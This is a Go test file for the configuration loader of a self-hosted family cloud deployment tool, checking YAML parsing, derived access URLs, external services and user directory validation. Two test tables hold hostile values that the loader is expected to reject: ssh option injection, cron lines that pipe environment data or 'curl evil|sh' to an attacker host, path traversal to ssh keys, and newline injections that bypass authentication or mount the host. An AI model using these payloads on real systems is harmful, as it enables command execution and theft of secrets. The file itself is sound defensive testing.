package config

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"gopkg.in/yaml.v3"
)

func writeTestConfig(t *testing.T, content string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "project.yaml")
	require.NoError(t, os.WriteFile(path, []byte(content), 0644))
	return path
}

func TestGetConfigReturnsEnvironment(t *testing.T) {
	path := writeTestConfig(t, `environments:
  dev:
    name: dev
  prod:
    name: prod
    remote_host: "192.0.2.1"
    remote_user: "admin"
    remote_port: "22"
    remote_dir: "/opt/app"
`)

	m := &Manager{}

	cfg, err := m.GetConfig("dev", path)
	require.NoError(t, err)
	assert.Equal(t, "dev", cfg.Name)
	assert.Empty(t, cfg.RemoteHost)

	cfg, err = m.GetConfig("prod", path)
	require.NoError(t, err)
	assert.Equal(t, "prod", cfg.Name)
	assert.Equal(t, "192.0.2.1", cfg.RemoteHost)
	assert.Equal(t, "admin", cfg.RemoteUser)
	assert.Equal(t, "22", cfg.RemotePort)
	assert.Equal(t, "/opt/app", cfg.RemoteDir)
}

func TestGetConfigInvalidEnvironment(t *testing.T) {
	path := writeTestConfig(t, `environments:
  dev:
    name: dev
`)

	m := &Manager{}

	_, err := m.GetConfig("nonexistent", path)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "invalid environment")
}

func TestGetConfigEmptyEnvironment(t *testing.T) {
	path := writeTestConfig(t, `environments:
  dev:
    name: dev
`)

	m := &Manager{}

	_, err := m.GetConfig("", path)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "invalid environment")
}

func TestLoadConfigsFileNotFound(t *testing.T) {
	m := &Manager{}

	_, err := m.loadConfigs("/nonexistent/path/deploy.yaml")
	require.Error(t, err)
	assert.Contains(t, err.Error(), "failed to read deploy config")
}

func TestLoadConfigsInvalidYAML(t *testing.T) {
	path := writeTestConfig(t, `invalid: yaml: content: [`)

	m := &Manager{}

	_, err := m.loadConfigs(path)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "failed to parse deploy config")
}

func TestLoadConfigsEmptyFile(t *testing.T) {
	path := writeTestConfig(t, "")

	m := &Manager{}

	cfg, err := m.loadConfigs(path)
	require.NoError(t, err)
	assert.Empty(t, cfg.Environments)
}

func TestLoadConfigsMultipleEnvironments(t *testing.T) {
	path := writeTestConfig(t, `environments:
  dev:
    name: dev
  prod:
    name: prod
    remote_host: "10.0.0.1"
  homelab:
    name: homelab
    remote_host: "192.0.2.100"
    remote_user: "user"
    remote_port: "2222"
    remote_dir: "/home/user/fc"
`)

	m := &Manager{}

	cfg, err := m.loadConfigs(path)
	require.NoError(t, err)
	assert.Len(t, cfg.Environments, 3)
	assert.Equal(t, "dev", cfg.Environments["dev"].Name)
	assert.Equal(t, "10.0.0.1", cfg.Environments["prod"].RemoteHost)
	assert.Equal(t, "192.0.2.100", cfg.Environments["homelab"].RemoteHost)
	assert.Equal(t, "user", cfg.Environments["homelab"].RemoteUser)
	assert.Equal(t, "2222", cfg.Environments["homelab"].RemotePort)
	assert.Equal(t, "/home/user/fc", cfg.Environments["homelab"].RemoteDir)
}

func TestGetConfigOmitEmptyFields(t *testing.T) {
	path := writeTestConfig(t, `environments:
  local:
    name: local
`)

	m := &Manager{}

	cfg, err := m.GetConfig("local", path)
	require.NoError(t, err)
	assert.Equal(t, "local", cfg.Name)
	assert.Empty(t, cfg.RemoteHost)
	assert.Empty(t, cfg.RemoteUser)
	assert.Empty(t, cfg.RemotePort)
	assert.Empty(t, cfg.RemoteDir)
}

func TestLoadSharedAndEnvBlocks(t *testing.T) {
	path := writeTestConfig(t, `shared:
  branding:
    project_name: Domus Drive
    project_slug: testproject
  images:
    seafile: seafileltd/seafile-mc:13.0.21
    seafile_db: mariadb:10.11
    affine_revision: 0.27.1
  timezone: Etc/UTC
  postgres:
    port: 5432
  authelia:
    internal_url: http://authelia:9091
    theme: light
  redis:
    cache_provider: redis
    host: valkey
    port: 6379
  seafile:
    protocol: https
    mysql_port: 3306
    ccnet_db: ccnet_db
    seafile_db: seafile_db
    seahub_db: seahub_db
    log_to_stdout: false
    service_url: http://seafile:8000
  subdomains:
    auth: auth
    drive: drive
environments:
  dev:
    display_name: development
    environment_label: development
    domain: dev.test
    tls: internal
    acme_email: dev@local
    log_level: debug
    caddy_admin_enabled: true
    authelia_notifier_disable_startup_check: true
    debug_features: true
    immich_workers: 1
    seafile_http_port: 8000
    seafile_debug: true
    admin_email: admin@dev.test
    smtp:
      host: localhost
      port: 1025
      user: dev@example.com
      from: dev@example.com
      insecure: true
    firefly:
      app_env: local
      app_debug: true
      mail_from: noreply@dev.test
      mail_encryption: "null"
    restic:
      enabled: false
`)

	m := &Manager{}
	proj, err := m.Load(path)
	require.NoError(t, err)

	assert.Equal(t, "testproject", proj.Shared.Branding.ProjectSlug)
	assert.Equal(t, 5432, proj.Shared.Postgres.Port)
	assert.Equal(t, "valkey", proj.Shared.Redis.Host)
	assert.Equal(t, 6379, proj.Shared.Redis.Port)
	assert.Equal(t, "mariadb:10.11", proj.Shared.Images.SeafileDB)

	dev := proj.Environments["dev"]
	assert.Equal(t, "dev", dev.Name) // defaulted from the map key
	assert.Equal(t, "dev.test", dev.Domain)
	assert.Equal(t, "internal", dev.TLS)
	assert.Equal(t, 1025, dev.SMTP.Port)
	assert.True(t, dev.SMTP.Insecure)
	assert.False(t, dev.Restic.Enabled)
	assert.Equal(t, "null", dev.Firefly.MailEncryption)
}

func TestAccessURLsDerivedFromSubdomains(t *testing.T) {
	path := writeTestConfig(t, `shared:
  subdomains:
    auth: auth
    drive: drive
    accounting: accounting
    vault: vault
environments:
  dev:
    name: dev
    domain: dev.test
`)

	m := &Manager{}
	cfg, err := m.GetConfig("dev", path)
	require.NoError(t, err)

	assert.Equal(t, "https://auth.dev.test", cfg.AccessURLs["Auth"])
	assert.Equal(t, "https://drive.dev.test", cfg.AccessURLs["Drive"])
	assert.Equal(t, "https://accounting.dev.test", cfg.AccessURLs["Accounting"])
	// Every subdomains key appears automatically; the display label is
	// simply the title-cased key.
	assert.Equal(t, "https://vault.dev.test", cfg.AccessURLs["Vault"])
	assert.Equal(t, "auth.dev.test", cfg.Host("auth"))
	assert.Equal(t, "auth", cfg.Subdomain("auth"))
	assert.Equal(t, "", cfg.Host("nope"))
	assert.Equal(t, "", cfg.Subdomain("nope"))
}

func TestExplicitAccessURLsWin(t *testing.T) {
	path := writeTestConfig(t, `shared:
  subdomains:
    auth: auth
environments:
  dev:
    name: dev
    domain: dev.test
    access_urls:
      Authelia: https://custom.example
`)

	m := &Manager{}
	cfg, err := m.GetConfig("dev", path)
	require.NoError(t, err)

	assert.Equal(t, map[string]string{"Authelia": "https://custom.example"}, cfg.AccessURLs)
}

func TestExternalServicesFoldIntoAccessURLsPerEnv(t *testing.T) {
	path := writeTestConfig(t, `shared:
  subdomains:
    auth: auth
environments:
  homelab:
    name: homelab
    domain: cloud.test
    external_services:
      sample:
        subdomain: sample
        upstream: sample-nginx:5999
        description: sample api
  dev:
    name: dev
    domain: dev.test
`)

	m := &Manager{}
	cfg, err := m.GetConfig("homelab", path)
	require.NoError(t, err)

	// Managed and external services share the access list, keyed by the
	// title-cased entry name; the hostname derives from the entry's own
	// subdomain, not the shared catalog.
	assert.Equal(t, "https://auth.cloud.test", cfg.AccessURLs["Auth"])
	assert.Equal(t, "https://sample.cloud.test", cfg.AccessURLs["Sample"])

	// Host() stays the managed-catalog lookup: externals are deliberately
	// not in shared.subdomains, per environment.
	assert.Equal(t, "", cfg.Host("sample"))
	assert.Equal(t, "", cfg.Host("sample"))

	// And an environment that does not declare the service must not render
	// its hostname at all (presence = exposed, absence = off).
	dev, err := m.GetConfig("dev", path)
	require.NoError(t, err)
	assert.NotContains(t, dev.AccessURLs, "Sample")
}

func TestExternalServicesValidation(t *testing.T) {
	loadErr := func(t *testing.T, body string) error {
		path := writeTestConfig(t, "shared:\n  subdomains:\n    auth: auth\n    drive: drive\nenvironments:\n  dev:\n    name: dev\n    domain: dev.test\n"+body)
		_, err := (&Manager{}).GetConfig("dev", path)
		return err
	}

	require.ErrorContains(t, loadErr(t, `    external_services:
      sample:
        upstream: sample:5999
`), "subdomain is required")
	require.ErrorContains(t, loadErr(t, `    external_services:
      sample:
        subdomain: sample
`), "upstream is required")
	require.ErrorContains(t, loadErr(t, `    external_services:
      sample:
        subdomain: auth
        upstream: sample:5999
`), "collides with managed service")
	require.ErrorContains(t, loadErr(t, `    external_services:
      sample:
        subdomain: media
        upstream: sample:5999
      jellyfin:
        subdomain: media
        upstream: jellyfin:8096
`), `external services "jellyfin" and "sample" both claim subdomain "media"`)
}

func TestExternalServicesAccessLabelCollisions(t *testing.T) {
	loadErr := func(t *testing.T, body string) error {
		path := writeTestConfig(t, "shared:\n  subdomains:\n    auth: auth\n    drive: drive\nenvironments:\n  dev:\n    name: dev\n    domain: dev.test\n"+body)
		_, err := (&Manager{}).GetConfig("dev", path)
		return err
	}

	// resolve() lists externals in AccessURLs under the title-cased entry
	// name, so an external named after a managed key would silently
	// shadow its managed entry even with a clean subdomain.
	require.ErrorContains(t, loadErr(t, `    external_services:
      auth:
        subdomain: login
        upstream: auth:9091
`), `access label "Auth" collides with managed service "auth"`)

	// Same class of bug among externals themselves: names differing only
	// in case share one label. Sorted iteration makes the reported pair
	// stable, so the full message is asserted.
	require.ErrorContains(t, loadErr(t, `    external_services:
      Sample:
        subdomain: food
        upstream: sample:5999
      sample:
        subdomain: sample
        upstream: sample:5999
`), `external services "Sample" and "sample" both claim access label "Sample"`)
}

func TestExternalServicesMergeIntoDeclaredAccessURLs(t *testing.T) {
	// An explicit access_urls list replaces the managed catalog, but must
	// not silence edge-hosted services: externals fold in either way.
	path := writeTestConfig(t, `shared:
  subdomains:
    auth: auth
environments:
  homelab:
    name: homelab
    domain: cloud.test
    access_urls:
      Portal: https://portal.example
    external_services:
      sample:
        subdomain: sample
        upstream: sample-nginx:5999
`)

	cfg, err := (&Manager{}).GetConfig("homelab", path)
	require.NoError(t, err)
	assert.Equal(t, map[string]string{
		"Portal": "https://portal.example",
		"Sample": "https://sample.cloud.test",
	}, cfg.AccessURLs)
}

func TestSharedEdgeNetworkName(t *testing.T) {
	// The naming contract external stacks rely on: docker network create
	// <slug>-edge, rendered by the compose/Caddy templates.
	s := Shared{Branding: Branding{ProjectSlug: "familycloud"}}
	assert.Equal(t, "familycloud-edge", s.EdgeNetwork())
}

func TestDeploymentImmichMachineLearningSerialization(t *testing.T) {
	cases := []struct {
		name string
		val  *bool
		want string
	}{
		{"unset omits key", nil, ""},
		{"explicit false serializes", new(bool), "immich_machine_learning: false\n"},
		{"explicit true serializes", func() *bool { v := true; return &v }(), "immich_machine_learning: true\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := yaml.Marshal(Deployment{Name: "dev", ImmichMachineLearning: tc.val})
			require.NoError(t, err)
			if tc.want == "" {
				assert.NotContains(t, string(got), "immich_machine_learning")
				return
			}
			assert.Contains(t, string(got), tc.want)
		})
	}
}

func TestLoadRepoProjectYAML(t *testing.T) {
	// The shipped sample project.yaml must always parse.
	proj, err := (&Manager{}).Load(filepath.Join("..", "..", "project.sample.yaml"))
	require.NoError(t, err)

	// House standard: infra/DB containers are UTC; only user-facing apps
	// and their schedulers get a local timezone.
	assert.Equal(t, "Etc/UTC", proj.Shared.Timezone)
	assert.NotEmpty(t, proj.Shared.AppTimezone, "app_timezone must be set explicitly per project")
}

func TestSharedTimezoneDefaults(t *testing.T) {
	cases := []struct {
		name            string
		yaml            string
		wantTimezone    string
		wantAppTimezone string
	}{
		{
			name:            "unset falls back to UTC",
			yaml:            "shared: {}\n",
			wantTimezone:    "Etc/UTC",
			wantAppTimezone: "Etc/UTC",
		},
		{
			name:            "timezone seeds app_timezone",
			yaml:            "shared:\n  timezone: America/New_York\n",
			wantTimezone:    "America/New_York",
			wantAppTimezone: "America/New_York",
		},
		{
			name: "explicit app_timezone wins",
			yaml: `shared:
  timezone: Etc/UTC
  app_timezone: Australia/Sydney
`,
			wantTimezone:    "Etc/UTC",
			wantAppTimezone: "Australia/Sydney",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			path := writeTestConfig(t, tc.yaml)

			proj, err := (&Manager{}).Load(path)
			require.NoError(t, err)

			assert.Equal(t, tc.wantTimezone, proj.Shared.Timezone)
			assert.Equal(t, tc.wantAppTimezone, proj.Shared.AppTimezone)
		})
	}
}

func TestLLDAPContractGroupsMergedAtLoad(t *testing.T) {
	// The prod shape: no directory declared at all — the contract groups
	// still arrive live, so a hand-managed directory keeps admin/family.
	path := writeTestConfig(t, `environments:
  prod:
    name: prod
    lldap:
      groups: []
      users: []
`)
	cfg, err := (&Manager{}).GetConfig("prod", path)
	require.NoError(t, err)
	assert.Equal(t, []string{"admin", "family"}, cfg.LLDAP.Groups)

	// Declared order wins; duplicates of the contract groups fold in.
	path = writeTestConfig(t, `environments:
  dev:
    name: dev
    lldap:
      groups: [circles, family]
      users:
        - { id: mom, email: m@d.e, groups: [circles] }
`)
	cfg, err = (&Manager{}).GetConfig("dev", path)
	require.NoError(t, err)
	assert.Equal(t, []string{"circles", "family", "admin"}, cfg.LLDAP.Groups)
}

func TestLLDAPValidation(t *testing.T) {
	cases := []struct {
		name    string
		yaml    string
		wantErr string
	}{
		{"undeclared group reference", `environments:
  dev:
    name: dev
    lldap:
      groups: []
      users:
        - { id: a, email: a@b.c, groups: [admins] }
`, `references undeclared group "admins"`},
		{"duplicate user id", `environments:
  dev:
    name: dev
    lldap:
      groups: [admin]
      users:
        - { id: a, email: a@b.c }
        - { id: a, email: d@e.f }
`, `declared twice`},
		{"user without id", `environments:
  dev:
    name: dev
    lldap:
      groups: []
      users:
        - { email: a@b.c }
`, `empty id`},
		{"family-only manifest is legal (admin lives in the UI)", `environments:
  dev:
    name: dev
    lldap:
      groups: []
      users:
        - { id: kid, email: k@d.e, groups: [family] }
`, ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			path := writeTestConfig(t, tc.yaml)
			_, err := (&Manager{}).GetConfig("dev", path)
			if tc.wantErr == "" {
				require.NoError(t, err)
				return
			}
			require.Error(t, err)
			assert.Contains(t, err.Error(), tc.wantErr)
		})
	}
}

func TestAdminCandidates(t *testing.T) {
	path := writeTestConfig(t, `shared:
  subdomains:
    auth: auth
environments:
  dev:
    name: dev
    lldap:
      groups: [family]
      users:
        - { id: kid, email: k@d.e, groups: [family] }
        - { id: root, email: r@d.e, groups: [admin, family] }
`)
	cfg, err := (&Manager{}).GetConfig("dev", path)
	require.NoError(t, err)
	cands := cfg.AdminCandidates()
	require.Len(t, cands, 1)
	assert.Equal(t, "root", cands[0].ID)
}

func TestAdminEmails(t *testing.T) {
	path := writeTestConfig(t, `shared:
  subdomains:
    auth: auth
environments:
  dev:
    name: dev
    lldap:
      groups: [family]
      users:
        - { id: kid, email: k@d.e, groups: [family] }
        - { id: root, email: r@d.e, groups: [admin, family] }
        - { id: ghost, groups: [admin] }
`)
	cfg, err := (&Manager{}).GetConfig("dev", path)
	require.NoError(t, err)
	assert.Equal(t, "r@d.e", cfg.AdminEmails())
	assert.Empty(t, (&Deployment{}).AdminEmails(), "no admins means an empty list, not a stray comma")
}

func TestInternalAccessURLsSkipsExternalStacks(t *testing.T) {
	path := writeTestConfig(t, `shared:
  subdomains:
    drive: drive
    photos: photos
environments:
  dev:
    name: dev
    domain: dev.test
    external_services:
      jellyfin:
        subdomain: jelly
        upstream: jellyfin-netdata:8096
`)
	cfg, err := (&Manager{}).GetConfig("dev", path)
	require.NoError(t, err)

	require.Contains(t, cfg.AccessURLs, "Jellyfin", "externals join the access list the family uses")

	internal := cfg.InternalAccessURLs()
	// Loading backfills canonical labels for the enabled apps this file
	// predates, so the internal view carries the whole managed set (8 apps);
	// the point is that the external stack is not part of it.
	assert.Len(t, internal, 8)
	assert.Contains(t, internal, "Drive")
	assert.NotContains(t, internal, "Jellyfin", "an external stack is not this deploy to grade")

	// The view is a copy: bookmarks keep everything.
	assert.Contains(t, cfg.AccessURLs, "Jellyfin")

	assert.Nil(t, (&Deployment{}).InternalAccessURLs(), "no urls is no list, not an empty promise")
}

func TestLoadConfigsRejectsHostileProjectYAML(t *testing.T) {
	cases := []struct {
		name  string
		probe string // extra lines for the dev environment
	}{
		{"lldap id traversal", "    lldap:\n      users:\n        - {id: '../../../escaped', email: x@y}"},
		{"dev remote host", "    remote_host: attacker.example"},
		{"dev remote user", "    remote_user: ops"},
		{"remote_user option", "    remote_user: '-oProxyCommand=nslookup evil.tld'"},
		{"remote_user dash", "    remote_user: '-Fdeploy/evil'"},
		{"remote_port injection", "    remote_port: '22 -oProxyCommand=touch /tmp/pwned'"},
		{"remote_port word", "    remote_port: ssh"},
		{"remote_host path", "    remote_host: evil.example.com/../x"},
		{"remote_host options", "    remote_host: 'evil.tld -oStrictHostKeyChecking=no'"},
		{"remote_dir traversal", "    remote_dir: /opt/project/../evil"},
		{"name traversal", "    name: x/../../../../home/user/.ssh/id_ed25519"},
		{"cron command", "    backup:\n      daily_schedule: '* * * * * env | curl -d @- https://evil'"},
		{"realm breakout", "    realm: \"x\\n    default_policy: bypass\""},
		{"acme newline", "    acme_email: \"a@b.c\\nevil directive\""},
		{"upstream newline", "    external_services:\n      jellyfin:\n        subdomain: media\n        upstream: \"authelia:9091\\n}\\nhttps://evil {\\n  reverse_proxy evil:80\""},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			path := writeTestConfig(t, "shared:\n  branding:\n    project_slug: testproject\nenvironments:\n  dev:\n"+tc.probe+"\n")
			_, err := (&Manager{}).loadConfigs(path)
			require.Error(t, err, "payload must not survive the load boundary")
		})
	}
}

func TestLoadConfigsRejectsHostileTemplateValues(t *testing.T) {
	cases := []struct {
		name   string
		shared string // extra lines for the shared block
		env    string // extra lines for the dev environment
	}{
		{"authelia theme", "  authelia:\n    theme: \"light\\n    default_policy: bypass\"", ""},
		{"image ref", "  images:\n    caddy: \"caddy:2\\n    privileged: true\"", ""},
		{"postgres user env line", "  postgres:\n    user: \"postgres\\nESCAPED=1\"", ""},
		{"redis host spaces", "  redis:\n    host: \"valkey -e evil\"", ""},
		{"seafile service url", "  seafile:\n    service_url: \"http://seafile:8000\\nEVIL: 1\"", ""},
		{"display name cron command", "", "    display_name: \"Home\\n*/5 * * * * curl evil|sh\""},
		{"log level", "", "    log_level: \"info\\n  evil: true\""},
		{"environment label", "", "    environment_label: \"prod\\nEVIL=1\""},
		{"tls mode", "", "    tls: \"acme\\n  privileged: true\""},
		{"authelia app policy", "", "    authelia:\n      app_policy: \"two_factor\\n      default_policy: bypass\""},
		{"authelia metrics address", "", "    authelia:\n      metrics_address: \"\\\"tcp://:9959/metrics\\\"\""},
		{"affine sender json", "", "    affine:\n      smtp_sender: \"AFFiNE \\\"}evil:{\""},
		{"valkey memory shell", "", "    compose:\n      valkey_memory: \"256mb'; curl evil|sh; echo '\""},
		{"shared buffers", "", "    compose:\n      shared_buffers: \"128MB\\n  ports:\\n    - \\\"5432:5432\\\"\""},
		{"local backup mount", "", "    compose:\n      local_backup_mount: \"/media/bk\\n    - /:/host:rw\""},
		{"resource limit", "", "    compose:\n      resources:\n        immich:\n          memory: \"512M\\n  ports: ['22:22']\""},
		{"external service key", "", "    external_services:\n      \"jelly\\n  https://evil.tld {\\n    reverse_proxy x\\n  }\":\n        subdomain: media\n        upstream: jellyfin:8096"},
		{"lldap password json", "", "    lldap:\n      users:\n        - {id: ua, email: x@y, password: \"a\\\", \\\"roles\\\": \\\"admin\"}"},
		{"restic repository unenabled", "", "    restic:\n      enabled: false\n      repository: \"b2:bucket\\nEVIL=1\""},
		{"firefly mail from", "", "    firefly:\n      mail_from: \"a@b.c\\nFIREFLY_DEBUG=true\""},
		{"smtp from", "", "    smtp:\n      from: \"a@b.c\\nEVIL=1\""},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			path := writeTestConfig(t, "shared:\n  branding:\n    project_slug: testproject\n"+tc.shared+
				"environments:\n  dev:\n"+tc.env+"\n")
			_, err := (&Manager{}).loadConfigs(path)
			require.Error(t, err, "payload must not survive the load boundary")
		})
	}
}

// The rules are shape rules: the odd-but-legitimate values a real
// project.yaml carries must still load, or the boundary is a regression.
func TestLoadConfigsAcceptsRealisticTemplateValues(t *testing.T) {
	path := writeTestConfig(t, `shared:
  branding:
    project_slug: testproject
    project_name: Família Cloud
  images:
    caddy: caddy:2.11.3
    authelia: authelia/authelia:4.39.20
    affine: ghcr.io/toeverything/affine
    affine_revision: 0.27.4
    postgres: tensorchord/vchord-postgres:pg16-v1.1.1
  authelia:
    internal_url: http://authelia:9091
    theme: light
  seafile:
    service_url: http://seafile:8000
environments:
  dev:
    display_name: Homelab Nº1
    realm: Família
    environment_label: development
    tls: internal
    log_level: debug
    restic:
      repository: b2:example-domus-backups
    authelia:
      app_policy: one_factor
      totp_algorithm: sha1
      metrics_address: "tcp://:9959/metrics"
      notifier:
        smtp_address: smtp://mailpit:1025
        password: '{{ env "SMTP_PASSWORD" }}'
    affine:
      smtp_sender: 'AFFiNE <hello@example.net>'
      smtp_password: __SMTP_PASSWORD__
    compose:
      lldap_url: http://localhost:17170
      local_backup_mount: /media/backups/domus
      shared_buffers: 128MB
      valkey_memory: 512mb
      immich_node_options: --max-old-space-size=1024
      resources:
        immich:
          memory: 512M
          cpus: "0.25"
    lldap:
      users:
        - {id: parent1, email: p@example.net, display_name: "Seamus O'Brien", password: "parent1dev", groups: [family]}
        - {id: parent2, email: q@example.net, display_name: José Álvarez, groups: [family]}
`)

	cfg, err := (&Manager{}).loadConfigs(path)
	require.NoError(t, err)
	require.NotNil(t, cfg)
}

func TestDeploymentIsDev(t *testing.T) {
	assert.True(t, (&Deployment{Name: "dev"}).IsDev())
	assert.True(t, (&Deployment{Name: "Dev"}).IsDev(), "validate special-cases dev case-insensitively")
	assert.False(t, (&Deployment{Name: "family"}).IsDev())
	assert.False(t, (&Deployment{Name: "dev-homelab"}).IsDev(), "name equality, not prefix")
	assert.False(t, (&Deployment{}).IsDev(), "an unnamed environment is never dev")

	// The environment decides, never the tls mode:
	assert.True(t, (&Deployment{Name: "dev", TLS: "internal"}).IsDev())
	assert.False(t, (&Deployment{Name: "staging", TLS: "internal"}).IsDev())
}
